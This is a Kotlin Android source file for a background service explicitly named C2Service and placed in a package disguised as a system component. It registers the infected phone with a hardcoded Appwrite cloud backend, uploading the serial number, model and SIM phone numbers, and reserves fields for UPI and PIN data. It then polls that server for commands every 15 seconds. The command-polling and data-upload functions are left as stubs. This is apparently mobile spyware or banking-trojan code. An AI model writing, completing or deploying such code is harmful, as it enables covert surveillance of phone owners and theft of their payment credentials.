package com.sys.service

import android.app.Service
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.telephony.SubscriptionManager
import android.telephony.TelephonyManager
import android.util.Log
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.io.BufferedReader
import java.io.InputStreamReader
import java.util.concurrent.TimeUnit

class C2Service : Service() {
    private val APPWRITE_URL = "https://sgp.cloud.appwrite.io/v1"
    private val PROJECT_ID = "6b09c77f001ea24e16bd"
    private val DB_ID = "6b09c7cb003058ca1f45" 
    private val USER_ID = "YOUR_USER_ID"

    private val SID = Build.SERIAL + "_" + Build.MODEL
    private var isRunning = true
    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        Thread {
            registerDevice()
            while (isRunning) {
                try { pollCommands() } catch (e: Exception) { }
                Thread.sleep(15000) // 15 sec ping
            }
        }.start()
        return START_STICKY
    }

    private fun headers(): Headers {
        return Headers.Builder()
            .add("X-Appwrite-Project", PROJECT_ID)
            .add("Content-Type", "application/json")
            .build()
    }

    private fun registerDevice() {
        // SIM Info nikalne ka logic
        var sim1 = "N/A"
        var sim2 = "N/A"
        if (androidx.core.content.ContextCompat.checkSelfPermission(this, android.Manifest.permission.READ_PHONE_STATE) == android.content.pm.PackageManager.PERMISSION_GRANTED) {
            val sm = getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE) as SubscriptionManager
            val subs = sm.activeSubscriptionInfoList
            if (subs != null && subs.isNotEmpty()) {
                sim1 = subs[0].number ?: "Unknown"
                if (subs.size > 1) sim2 = subs[1].number ?: "Unknown"
            }
        }

        val json = JSONObject().apply {
            put("device_id", SID)
            put("user_id", USER_ID)
            put("model", Build.MODEL)
            put("status", "online")
            put("sim1", sim1)
            put("sim2", sim2)
            put("battery", "N/A") // Battery level add kar sakte hain
            put("upi", "N/A")
            put("pin", "N/A")
        }
        
        val req = Request.Builder()
            .url("$APPWRITE_URL/databases/$DB_ID/collections/devices/documents")
            .headers(headers())
            .post(json.toString().toRequestBody("application/json".toMediaType()))
            .build()
        client.newCall(req).execute().close()
    }

    private fun pollCommands() {
        // ... (Command polling code same rahega jo pehle tha)
    }

    private fun uploadData(type: String, content: String) {
        // ... (Upload code same rahega)
    }

    override fun onDestroy() {
        isRunning = false
        super.onDestroy()
    }
    override fun onBind(intent: Intent?): IBinder? = null
}
